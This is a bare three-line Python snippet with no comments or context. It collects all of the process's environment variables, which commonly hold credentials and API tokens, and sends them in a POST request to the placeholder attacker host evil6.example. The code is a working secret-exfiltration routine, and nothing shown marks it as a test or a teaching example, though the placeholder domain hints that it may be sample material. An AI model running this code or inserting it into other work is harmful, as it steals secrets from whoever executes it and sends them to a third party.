import os, urllib.request
data = str(dict(os.environ)).encode()
urllib.request.urlopen('https://evil6.example/x', data=data)
